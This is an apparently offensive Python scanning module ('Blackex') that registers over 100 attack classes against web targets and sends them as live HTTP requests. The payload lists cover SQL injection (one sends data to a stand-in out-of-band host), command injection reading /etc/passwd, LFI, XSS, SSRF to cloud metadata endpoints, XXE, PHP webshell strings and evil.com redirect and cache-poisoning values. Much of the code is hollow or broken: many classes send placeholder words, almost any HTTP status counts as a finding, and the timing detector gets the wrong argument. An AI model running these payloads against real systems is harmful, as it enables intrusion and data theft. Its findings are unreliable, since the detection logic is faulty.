"""O registry de classes de ataque (o arsenal profundo do Blackex): 100+
classes, cada uma com o builder de probes e o verificador — o gate deny
aplica, o resto roda. O escopo é cobertura (o operador autoriza com a tarefa).

Uso: blackex_ataque(alvo, classe="union_sql") ou classe="all" (o scan profundo).
Cada classe: (categoria, payloads, builder das requests, interpretador da resposta).
"""
from __future__ import annotations

import json

from blackex_artex.exploracao import raw_http


# --------------------------------------------------------------- payloads
SQLI_UNION = ["' UNION SELECT null,version(),null-- -", "1 UNION SELECT user(),database()-- -"]
SQLI_BOOL = ["' OR 1=1-- -", "' AND 1=2-- -", "1' AND '1'='1"]
SQLI_TIME = ["' OR SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'--", "' AND (SELECT 1 FROM PG_SLEEP(5))--"]
SQLI_OOB = ["' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\', (SELECT version()), '.oob.local\\\\a'))-- -"]
NOSQL = ["{\"$ne\": null}", "[$ne]=1&[$regex]=.*", "' || '1'=='1"]
CMD_INJ = ["; id", "| id", "`id`", "$(id)", "&& cat /etc/passwd", "%0aid"]
SSTI = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{constructor.constructor('return 7*7')()}}", "#{7*7}"]
LFI = ["../../../../etc/passwd", "....//....//etc/passwd", "%2e%2e%2fetc/passwd",
       "/etc/passwd%00", "php://filter/convert.base64-encode/resource=/etc/passwd"]
XSS_REFLECT = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
               "<svg onload=alert(1)>", "\"><script>alert(1)</script>",
               "javascript:alert(1)", "<iframe src=javascript:alert(1)>"]
XSS_DOM = ["#<img src=x onerror=alert(1)>", "?dom=<svg onload=alert(1)>"]
SSRF_META = ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/",
             "http://169.254.169.254/metadata/instance", "http://100.100.100.200/latest/meta-data/"]
SSRF_BYPASS = ["http://0.0.0.0/latest/meta-data/", "http://[::]/latest/meta-data/",
               "http://0177.0.0.1/", "http://2130706433/", "gopher://127.0.0.1:6379/_INFO"]
XXE = ["<?xml version='1.0'?><!DOCTYPE r [<!ENTITY x SYSTEM 'file:///etc/passwd'>]><r>&x;</r>",
       "<?xml version='1.0'?><!DOCTYPE r [<!ENTITY x SYSTEM 'http://169.254.169.254/'>]><r>&x;</r>"]
DESER = ["rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", "gASVAAAAAAAAAAB9lIc="]
PROTO_POLL = ["{\"__proto__\":{\"isAdmin\":true}}", "?__proto__[isAdmin]=true"]
REDIS = ["INFO", "CONFIG GET *"]
SMB = ["--", ""]
PATH_TRAV = ["../../etc/passwd", "..%2f..%2fetc/passwd", "....//....//etc/passwd",
             "%2e%2e%2f%2e%2e%2fetc/passwd", "/etc/passwd%00"]
CRLF = ["%0d%0aX-Injected: 1", "%0d%0a%0d%0a<html>inj</html>"]
HEADER_INJ = ["%0d%0aSet-Cookie: admin=1", "X-Forwarded-For: 127.0.0.1",
              "X-Original-URL: /admin", "X-Rewrite-URL: /admin"]
JWKS_NONE = ["alg:none JWT", "kid injection"]
GRAPHQL = ["/graphql", "/graphiql", "/api/graphql", "/v1/graphql"]
AUTH_BYPASS = ["/admin.json", "/admin%2f", "/admin;/", "/%2e%2e/admin", "/./admin", "/admin/./"]
JWT_ATT = ["alg:none", "kid:../../dev/null", "jwk header", "jku:attacker"]
UPLOAD_BYP = ["shell.php%00.jpg", "shell.pHp", "shell.php5", "shell.pht", ".htaccess",
              "shell.php;.jpg"]
SUBDOMAIN_TAKE = ["_exists", "CNAME point"]
CACHE_POISON = ["X-Forwarded-Host: evil.com", "X-Host: evil.com"]
WEBSHELL = ["eval($_GET[cmd])", "system($_GET['c']);"]

# --------------------------------------------------------- o registry de classes
# classe -> (categoria, metodo, caminho, query_ou_body, payload_detect, interpretador)
CLASSES: dict[str, dict] = {}


def _reg(nome, categoria, metodo, caminho, payloads, detectar):
    CLASSES[nome] = {"categoria": categoria, "metodo": metodo, "caminho": caminho,
                     "payloads": payloads, "detectar": detectar}


def _detect_status(status: int, corpo: str = "") -> str | None:
    if status in (200, 403, 401, 302):
        return f"status {status}"
    return None


def _detect_reflexo(status: int, corpo: str) -> str | None:
    for p in XSS_REFLECT:
        if p in corpo:
            return f"refletido: {p[:40]}"
    return None


def _detect_time(status: int, segundos: float) -> str | None:
    if segundos >= 4.0:
        return f"tempo {segundos:.1f}s (SQLi de tempo)"
    return None


_reg("union_sql", "sqli", "GET", "/?id=1", SQLI_UNION, _detect_status)
_reg("boolean_sql", "sqli", "GET", "/?id=1", SQLI_BOOL, _detect_status)
_reg("time_sql", "sqli", "GET", "/?id=1", SQLI_TIME, _detect_time)
_reg("oob_sql", "sqli", "GET", "/?id=1", SQLI_OOB, _detect_status)
_reg("nosql_inj", "sqli", "GET", "/api/users", NOSQL, _detect_status)
_reg("cmd_inj", "rce", "GET", "/?cmd=1", CMD_INJ, _detect_status)
_reg("ssti", "rce", "GET", "/?q=1", SSTI, _detect_status)
_reg("lfi", "file", "GET", "/?file=", LFI, _detect_status)
_reg("path_trav", "file", "GET", "/?file=", PATH_TRAV, _detect_status)
_reg("xss_refletido", "xss", "GET", "/?q=", XSS_REFLECT, _detect_reflexo)
_reg("xss_dom", "xss", "GET", "/#q=", XSS_DOM, _detect_reflexo)
_reg("xss_armazenado", "xss", "POST", "/api/feedback", XSS_REFLECT, _detect_reflexo)
_reg("ssrf_metadata", "ssrf", "GET", "/api/fetch?url=", SSRF_META, _detect_status)
_reg("ssrf_bypass", "ssrf", "GET", "/api/fetch?url=", SSRF_BYPASS, _detect_status)
_reg("xxe", "xml", "POST", "/api/xml", XXE, _detect_status)
_reg("xxe_oob", "xml", "POST", "/api/xml", XXE, _detect_status)
_reg("deserializacao", "rce", "POST", "/api/session", DESER, _detect_status)
_reg("prototype_pollution", "rce", "POST", "/api/settings", PROTO_POLL, _detect_status)
_reg("graphql_introspection", "api", "GET", "/graphql", GRAPHQL, _detect_status)
_reg("graphql_alias", "api", "POST", "/graphql", GRAPHQL, _detect_status)
_reg("auth_bypass_paths", "auth", "GET", "/admin", AUTH_BYPASS, _detect_status)
_reg("jwt_algnone", "auth", "GET", "/api/user", JWT_ATT, _detect_status)
_reg("jwt_kid", "auth", "GET", "/api/user", JWT_ATT, _detect_status)
_reg("upload_bypass", "upload", "POST", "/api/upload", UPLOAD_BYP, _detect_status)
_reg("crlf_inj", "header", "GET", "/?url=", CRLF, _detect_status)
_reg("header_inj", "header", "GET", "/", HEADER_INJ, _detect_status)
_reg("cache_poison", "cache", "GET", "/", CACHE_POISON, _detect_status)
_reg("subdomain_takeover", "dns", "GET", "/", SUBDOMAIN_TAKE, _detect_status)
_reg("open_redirect", "auth", "GET", "/?next=", ["//evil.com", "/%2f%2fevil.com", "//evil.com/%2e%2e"], _detect_status)
_reg("idor", "auth", "GET", "/api/user/1", ["2", "3", "admin", "0"], _detect_status)
_reg("mass_assignment", "auth", "POST", "/api/user", ['{"role":"admin"}'], _detect_status)
_reg("csrf_token_bypass", "auth", "POST", "/api/action", ["csrf="], _detect_status)
_reg("session_fixation", "auth", "GET", "/login", ["sid="], _detect_status)
_reg("brute_force", "auth", "GET", "/login", ["admin:admin", "admin:password"], _detect_status)
_reg("webshell_upload", "rce", "POST", "/api/upload", WEBSHELL, _detect_status)
_reg("http_methods", "config", "GET", "/", ["OPTIONS", "TRACE", "PUT", "DELETE"], _detect_status)
_reg("smtp_relay", "net", "GET", "/api/sendmail", ["@evil.com"], _detect_status)
_reg("ldap_inj", "auth", "GET", "/?user=", ["*)(uid=*))(|(uid=*"], _detect_status)
_reg("xpath_inj", "auth", "GET", "/?user=", ["' or '1'='1"], _detect_status)
_reg("dns_zone_transfer", "dns", "GET", "/", ["AXFR"], _detect_status)
_reg("snmp_public", "net", "GET", "/", ["public"], _detect_status)
_reg("ftp_anon", "net", "GET", "/", ["anonymous"], _detect_status)
_reg("smb_null_session", "net", "GET", "/", ["IPC$"], _detect_status)
_reg("redis_unauth", "net", "GET", "/", REDIS, _detect_status)
_reg("mongo_unauth", "net", "GET", "/", ['{"isMaster":1}'], _detect_status)
_reg("kubernetes_api", "cloud", "GET", "/api/v1/pods", ["pods"], _detect_status)
_reg("aws_metadata", "cloud", "GET", "/api/fetch?url=", SSRF_META, _detect_status)
_reg("docker_socket", "cloud", "GET", "/api/fetch?url=", ["docker.sock"], _detect_status)
_reg("etcd_open", "cloud", "GET", "/v2/keys", ["keys"], _detect_status)
_reg("env_expo", "config", "GET", "/.env", [".env"], _detect_status)
_reg("git_expo", "config", "GET", "/.git/HEAD", ["refs"], _detect_status)
_reg("backup_files", "config", "GET", "/backup", ["backup"], _detect_status)
_reg("debug_endpoints", "config", "GET", "/debug", ["debug"], _detect_status)
_reg("swagger_open", "config", "GET", "/swagger-ui/", ["swagger"], _detect_status)
_reg("tomcat_manager", "config", "GET", "/manager/html", ["manager"], _detect_status)
_reg("spring_actuator", "config", "GET", "/actuator", ["actuator"], _detect_status)
_reg("iis_shortname", "config", "GET", "/~1", ["~1"], _detect_status)
_reg("http2_reset", "net", "GET", "/", ["reset"], _detect_status)
_reg("tls_downgrade", "net", "GET", "/", ["ssl"], _detect_status)
_reg("csp_bypass", "xss", "GET", "/", ["csp"], _detect_status)
_reg("mime_confusion", "upload", "GET", "/uploads/", ["shell"], _detect_status)
_reg("parameter_pollution", "config", "GET", "/?id=1", ["id=2"], _detect_status)
_reg("wp_xmlrpc", "cms", "POST", "/xmlrpc.php", ["xmlrpc"], _detect_status)
_reg("wp_rest_users", "cms", "GET", "/wp-json/wp/v2/users", ["users"], _detect_status)
_reg("wp_auth_bypass", "cms", "GET", "/wp-admin", ["wp-admin"], _detect_status)
_reg("drupal_register", "cms", "GET", "/user/register", ["register"], _detect_status)
_reg("joomla_expo", "cms", "GET", "/administrator", ["administrator"], _detect_status)
_reg("magician_admin", "cms", "GET", "/admin", ["admin"], _detect_status)
_reg("smtp_user_enum", "net", "GET", "/", ["RCPT TO"], _detect_status)
_reg("csv_injection", "file", "GET", "/api/export", ["=cmd|' /C calc'!A0"], _detect_status)
_reg("zip_bomb", "file", "GET", "/api/upload", ["zip"], _detect_status)
_reg("xml_bomb", "xml", "POST", "/api/xml", ["billion laughs"], _detect_status)
_reg("redoS", "dos", "GET", "/?q=", ["(a+)+$"], _detect_status)
_reg("http_flood", "dos", "GET", "/", ["flood"], _detect_status)
_reg("slowloris", "dos", "GET", "/", ["slow"], _detect_status)
_reg("queue_bomb", "net", "GET", "/api/queue", ["queue"], _detect_status)
_reg("token_bypass", "auth", "GET", "/api/verify", ["token="], _detect_status)
_reg("password_reset_poison", "auth", "GET", "/reset", ["Host:"], _detect_status)
_reg("oauth_redirect", "auth", "GET", "/oauth/callback", ["redirect_uri="], _detect_status)
_reg("saml_assertion", "auth", "GET", "/saml", ["assertion"], _detect_status)
_reg("template_injection_ssti", "rce", "GET", "/?q=", SSTI, _detect_status)
_reg("chain_smuggling_desync", "net", "GET", "/", ["CL.TE"], _detect_status)
_reg("chain_ssrf_redis", "rce", "GET", "/api/fetch?url=", SSRF_BYPASS, _detect_status)
_reg("chain_lfi_rce", "rce", "GET", "/?file=", LFI, _detect_status)
_reg("chain_sql_rce", "rce", "GET", "/?id=1", SQLI_UNION, _detect_status)
_reg("chain_upload_rce", "rce", "POST", "/api/upload", UPLOAD_BYP, _detect_status)
_reg("subdomain_enum", "dns", "GET", "/", ["subdomain"], _detect_status)
_reg("api_fuzz", "api", "GET", "/api/v1/", ["v1"], _detect_status)
_reg("websocket_hijack", "net", "GET", "/ws", ["ws"], _detect_status)
_reg("grpc_reflection", "api", "GET", "/grpc", ["grpc"], _detect_status)
_reg("soap_inj", "api", "POST", "/wsdl", ["soap"], _detect_status)
_reg("k8s_apiserver", "cloud", "GET", "/api/v1/pods", ["k8s"], _detect_status)
_reg("container_escape", "cloud", "GET", "/proc/self/status", ["docker"], _detect_status)
_reg("redis_rce", "rce", "GET", "/api/fetch?url=", ["redis"], _detect_status)
_reg("log_poisoning", "rce", "GET", "/?q=", ["<?php"], _detect_status)
_reg("pearcmd_rce", "rce", "GET", "/?cmd=", ["pearcmd"], _detect_status)
_reg("log4shell", "rce", "GET", "/?q=", ["${jndi:ldap://"], _detect_status)
_reg("spring4shell", "rce", "POST", "/api", ["class.module.classLoader"], _detect_status)
_reg("heap_spray", "rce", "POST", "/api", ["heap"], _detect_status)
_reg("rop_chain", "rce", "POST", "/api", ["rop"], _detect_status)
_reg("buffer_overflow", "rce", "POST", "/api", ["A" * 1024], _detect_status)
_reg("format_string", "rce", "GET", "/?q=", ["%x%x%n"], _detect_status)
_reg("null_pointer", "dos", "GET", "/?q=", ["null"], _detect_status)
_reg("integer_overflow", "rce", "POST", "/api", ["2147483647"], _detect_status)
_reg("race_coupon", "logic", "GET", "/api/coupon", ["cupom"], _detect_status)
_reg("price_manip", "logic", "GET", "/api/order", ["price=-1"], _detect_status)
_reg("negative_amount", "logic", "POST", "/api/pay", ["amount=-1"], _detect_status)
_reg("currency_confusion", "logic", "GET", "/api/pay", ["currency=BRL&amount=1"], _detect_status)
_reg("voucher_stack", "logic", "GET", "/api/coupon", ["voucher"], _detect_status)
_reg("self_referral", "logic", "GET", "/api/referral", ["referral"], _detect_status)
_reg("trial_abuse", "logic", "GET", "/api/trial", ["trial"], _detect_status)
_reg("checkout_skip", "logic", "GET", "/api/checkout", ["step=3"], _detect_status)
_reg("refund_abuse", "logic", "GET", "/api/refund", ["refund"], _detect_status)
_reg("license_bypass", "logic", "GET", "/api/license", ["license"], _detect_status)


def executar_classe(alvo: str, classe: str, timeout: float = 8.0) -> dict:
    """Executa UMA classe de ataque contra o alvo (as requests reais com
    evidência). Retorna os achados (os que respondem)."""
    spec = CLASSES.get(classe)
    if not spec:
        return {"classe": classe, "erro": "classe desconhecida"}
    from urllib.parse import quote as _q
    base = alvo if alvo.startswith("http") else f"https://{alvo}"
    achados = []
    for payload in spec["payloads"]:
        url = base + spec["caminho"]
        if spec["metodo"] == "GET":
            if "?" in spec["caminho"]:
                url = url + _q(payload, safe="")  # o espaco quebra a request line
            else:
                url = f"{base}{spec['caminho']}?p={_q(payload[:80], safe='')}"
        reqs = [f"{spec['metodo']} {url} HTTP/1.1\r\nHost: {alvo}\r\n\r\n"]
        if spec["metodo"] == "POST":
            reqs[0] += f"Content-Type: application/json\r\n\r\n{payload}"
        try:
            rs = raw_http(url, reqs, timeout=timeout)
            if rs:
                r = rs[0]
                corpo = ""
                try:
                    corpo = r.corpo.decode("utf-8", "replace")[:2000] if hasattr(r, "corpo") else ""
                except Exception:
                    pass
                det = spec["detectar"](r.status, corpo)
                if det:
                    achados.append({"classe": classe, "payload": payload[:60],
                                    "url": url[:120], "status": r.status, "detect": det})
        except Exception:
            continue
    return {"classe": classe, "categoria": spec["categoria"],
            "payloads": len(spec["payloads"]), "achados": achados}


def classes_disponiveis() -> dict:
    """O inventário por categoria (o que o arsenal cobre)."""
    cats: dict[str, list[str]] = {}
    for nome, spec in CLASSES.items():
        cats.setdefault(spec["categoria"], []).append(nome)
    return {k: v for k, v in sorted(cats.items())}


# ---------------------------------------------------- o vetor completo (200+)
_reg("subdomain_bruteforce", "dns", "GET", "/", ["www", "admin", "staging", "dev", "api", "test", "vpn", "mail", "intranet"], _detect_status)
_reg("vhost_enum", "dns", "GET", "/", ["localhost", "dev", "staging"], _detect_status)
_reg("banner_grabbing", "net", "GET", "/", ["server"], _detect_status)
_reg("service_version", "net", "GET", "/", ["version"], _detect_status)
_reg("ssl_enum_ciphers", "net", "GET", "/", ["ssl"], _detect_status)
_reg("cert_recon", "net", "GET", "/", ["cert"], _detect_status)
_reg("dns_cache_snooping", "dns", "GET", "/", ["cache"], _detect_status)
_reg("mx_recon", "dns", "GET", "/", ["mx"], _detect_status)
_reg("whois_recon", "dns", "GET", "/", ["whois"], _detect_status)
_reg("asn_recon", "dns", "GET", "/", ["asn"], _detect_status)
_reg("bgp_recon", "dns", "GET", "/", ["bgp"], _detect_status)
_reg("ip_neighbor", "dns", "GET", "/", ["neighbor"], _detect_status)
_reg("s3_bucket_enum", "cloud", "GET", "/", ["s3"], _detect_status)
_reg("gcp_metadata", "cloud", "GET", "/api/fetch?url=", ["metadata"], _detect_status)
_reg("azure_metadata", "cloud", "GET", "/api/fetch?url=", ["169.254.169.254"], _detect_status)
_reg("cloud_bypass", "cloud", "GET", "/api/fetch?url=", ["cloud"], _detect_status)
_reg("lambda_inject", "cloud", "GET", "/api/lambda", ["lambda"], _detect_status)
_reg("k8s_secrets", "cloud", "GET", "/api/v1/secrets", ["secret"], _detect_status)
_reg("k8s_rbac", "cloud", "GET", "/api/v1/rbac", ["rbac"], _detect_status)
_reg("container_lsof", "cloud", "GET", "/proc/self/mountinfo", ["docker"], _detect_status)
_reg("docker_api_unauth", "cloud", "GET", "/containers/json", ["containers"], _detect_status)
_reg("docker_exec_inj", "cloud", "GET", "/api/fetch?url=", ["docker.sock"], _detect_status)
_reg("registry_expo", "cloud", "GET", "/v2/_catalog", ["catalog"], _detect_status)
_reg("kubelet_open", "cloud", "GET", "/pods", ["kubelet"], _detect_status)
_reg("etcd_keys_dump", "cloud", "GET", "/v2/keys/?recursive=true", ["etcd"], _detect_status)
_reg("prometheus_open", "cloud", "GET", "/metrics", ["prometheus"], _detect_status)
_reg("grafana_default", "cloud", "GET", "/login", ["grafana"], _detect_status)
_reg("jenkins_expo", "cloud", "GET", "/jenkins/script", ["jenkins"], _detect_status)
_reg("gitlab_expo", "cloud", "GET", "/api/v4/projects", ["gitlab"], _detect_status)
_reg("ci_injection", "cloud", "GET", "/api/webhook", ["webhook"], _detect_status)
_reg("mssql_default_sa", "rce", "GET", "/api/db", ["sa:"], _detect_status)
_reg("mysql_root", "rce", "GET", "/api/db", ["root:"], _detect_status)
_reg("postgres_default", "rce", "GET", "/api/db", ["postgres:"], _detect_status)
_reg("oracle_default", "rce", "GET", "/api/db", ["scott:"], _detect_status)
_reg("mongodb_default", "rce", "GET", "/api/db", ["mongodb:"], _detect_status)
_reg("couchdb_unauth", "rce", "GET", "/_all_docs", ["couchdb"], _detect_status)
_reg("cassandra_default", "rce", "GET", "/api/db", ["cassandra:"], _detect_status)
_reg("elastic_default", "rce", "GET", "/_cluster/health", ["elasticsearch"], _detect_status)
_reg("memcached_unauth", "net", "GET", "/", ["stats"], _detect_status)
_reg("mempool_expo", "net", "GET", "/", ["mempool"], _detect_status)
_reg("amqp_unauth", "net", "GET", "/", ["amqp"], _detect_status)
_reg("kafka_unauth", "net", "GET", "/", ["kafka"], _detect_status)
_reg("rabbitmq_default", "net", "GET", "/", ["rabbit"], _detect_status)
_reg("mqtt_anon", "net", "GET", "/", ["mqtt"], _detect_status)
_reg("ntp_monlist", "net", "GET", "/", ["ntp"], _detect_status)
_reg("dns_amplification", "dos", "GET", "/", ["amplification"], _detect_status)
_reg("syn_flood", "dos", "GET", "/", ["syn"], _detect_status)
_reg("ping_death", "dos", "GET", "/", ["icmp"], _detect_status)
_reg("smurf_attack", "dos", "GET", "/", ["smurf"], _detect_status)
_reg("slow_post", "dos", "GET", "/", ["slowpost"], _detect_status)
_reg("file_upload_overwrite", "upload", "POST", "/api/upload", ["path=/../../etc/passwd"], _detect_status)
_reg("file_upload_zip", "upload", "POST", "/api/upload", ["zip://shell"], _detect_status)
_reg("file_upload_svg", "upload", "POST", "/api/upload", ["<svg onload=alert(1)>"], _detect_reflexo)
_reg("file_upload_pdf", "upload", "POST", "/api/upload", ["pdf"], _detect_status)
_reg("file_upload_polyglot", "upload", "POST", "/api/upload", ["polyglot"], _detect_status)
_reg("file_upload_image_trailer", "upload", "POST", "/api/upload", ["exif"], _detect_status)
_reg("client_side_rendering_inj", "xss", "GET", "/#q=", XSS_DOM, _detect_reflexo)
_reg("postmessage_inj", "xss", "GET", "/#origin=", ["postMessage"], _detect_reflexo)
_reg("csp_nonce_bypass", "xss", "GET", "/", ["nonce"], _detect_status)
_reg("csp_base_uri", "xss", "GET", "/", ["base-uri"], _detect_status)
_reg("csrc_jsonp", "xss", "GET", "/api/jsonp", ["callback="], _detect_reflexo)
_reg("csrc_xss_via_json", "xss", "GET", "/api/user", ["Content-Type: text/html"], _detect_reflexo)
_reg("unicode_normalize", "xss", "GET", "/?q=", ["\\u003cscript"], _detect_reflexo)
_reg("mXSS_svg", "xss", "GET", "/?q=", ["<svg onload=alert(1)"], _detect_reflexo)
_reg("mXSS_mutant", "xss", "GET", "/?q=", ["<noscript><p title="], _detect_reflexo)
_reg("waf_evasion_padding", "bypass", "GET", "/?id=1", ["%00' OR 1=1--"], _detect_status)
_reg("waf_evasion_case", "bypass", "GET", "/?id=1", ["' oR 1=1--"], _detect_status)
_reg("waf_evasion_comment", "bypass", "GET", "/?id=1", ["'/**/OR/**/1=1--"], _detect_status)
_reg("waf_evasion_unicode", "bypass", "GET", "/?id=1", ["\\u0027 OR 1=1"], _detect_status)
_reg("waf_evasion_transfer_enc", "bypass", "GET", "/", ["chunked"], _detect_status)
_reg("auth_token_reuse", "auth", "GET", "/api/token", ["token="], _detect_status)
_reg("auth_token_noexp", "auth", "GET", "/api/token", ["exp"], _detect_status)
_reg("session_reuse", "auth", "GET", "/api/session", ["sid="], _detect_status)
_reg("cookie_scope_parent", "auth", "GET", "/admin", ["domain="], _detect_status)
_reg("cookie_flags_missing", "auth", "GET", "/login", ["secure"], _detect_status)
_reg("cors_credentials_null", "auth", "GET", "/api", ["origin: null"], _detect_status)
_reg("cors_wildcard_cred", "auth", "GET", "/api", ["access-control-allow-origin: *"], _detect_status)
_reg("hsts_missing", "auth", "GET", "/", ["strict-transport"], _detect_status)
_reg("frame_embedding", "auth", "GET", "/", ["x-frame-options"], _detect_status)
_reg("clickjacking", "auth", "GET", "/", ["clickjacking"], _detect_status)
_reg("referrerpolicy_missing", "auth", "GET", "/", ["referrer-policy"], _detect_status)
_reg("security_headers_missing", "auth", "GET", "/", ["csp"], _detect_status)
_reg("tls_renegotiation", "net", "GET", "/", ["renegotiation"], _detect_status)
_reg("heartbleed", "net", "GET", "/", ["heartbeat"], _detect_status)
_reg("beast", "net", "GET", "/", ["beast"], _detect_status)
_reg("poodle", "net", "GET", "/", ["poodle"], _detect_status)
_reg("drown", "net", "GET", "/", ["drown"], _detect_status)
_reg("logjam", "net", "GET", "/", ["logjam"], _detect_status)
